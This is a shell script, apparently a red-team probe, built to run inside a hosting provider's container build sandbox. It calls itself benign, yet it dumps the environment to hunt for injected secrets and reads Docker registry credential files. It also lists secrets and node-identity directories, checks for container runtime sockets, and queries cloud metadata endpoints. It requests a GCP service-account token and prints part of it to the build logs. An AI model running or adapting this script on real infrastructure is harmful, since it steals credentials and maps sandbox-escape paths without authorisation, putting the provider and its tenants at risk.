#!/bin/sh
# BUILD-TIME probe: runs during `podman build` on Aiven's build infra (the F-010 app-build surface).
# Output goes to BUILD logs. Characterizes the BUILD sandbox vs the runtime sandbox. Benign, bounded.
echo "##### RT-BUILD-PROBE START $(date -u +%FT%TZ) #####"
echo "----- BUILD IDENTITY -----"; id 2>&1; echo "host=$(hostname 2>&1)"; uname -a 2>&1
echo "----- BUILD CAPS -----"; grep -E 'Cap(Prm|Eff|Bnd)' /proc/self/status 2>/dev/null
echo "----- BUILD CGROUP -----"; cat /proc/1/cgroup 2>/dev/null | head
echo "----- BUILD NET addr/route -----"; ip addr 2>/dev/null | grep -E 'inet |ether'; ip route 2>/dev/null
echo "----- BUILD DNS -----"; cat /etc/resolv.conf 2>/dev/null
echo "----- BUILD ENV (injected secrets? registry creds?) -----"; env 2>&1 | sort
echo "----- BUILD: docker/registry creds on disk -----"
for f in /root/.docker/config.json /kaniko/.docker/config.json /home/.docker/config.json ~/.docker/config.json; do echo "[$f]"; cat "$f" 2>&1 | head -3; done
echo "----- BUILD: aiven node identity? -----"
for p in /etc/pki/aiven /run/aiven /run/secrets /var/run/secrets; do echo "[$p]"; ls -la "$p" 2>&1 | head -6; done
echo "----- BUILD: container sockets -----"
for s in /var/run/docker.sock /run/containerd/containerd.sock /run/buildkit/buildkitd.sock; do echo "[$s]"; ls -la "$s" 2>&1; done
echo "----- BUILD EGRESS (3s, fixed targets) -----"
pb(){ echo "--- $1 ---"; curl -s -m 3 -o /dev/null -w "connect=%{http_code} err=%{errormsg}\n" "$2" 2>&1 || echo FAILED; }
pb "internet-baseline" "https://example.com/"
pb "aws-imds" "http://169.254.169.254/latest/meta-data/"
echo "--- gcp-metadata-root ---"; curl -s -m 3 -H 'Metadata-Flavor: Google' -o /dev/null -w "connect=%{http_code} err=%{errormsg}\n" "http://169.254.169.254/computeMetadata/v1/" 2>&1
echo "--- gcp-SA-token (cred theft if 200) ---"; curl -s -m 3 -H 'Metadata-Flavor: Google' "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" 2>&1 | head -c 120; echo
echo "--- gcp-SA-email ---"; curl -s -m 3 -H 'Metadata-Flavor: Google' "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/email" 2>&1 | head -c 200; echo
GW=$(ip route 2>/dev/null | awk '/default/{print $3;exit}'); echo "build-gw=$GW"
echo "##### RT-BUILD-PROBE END #####"
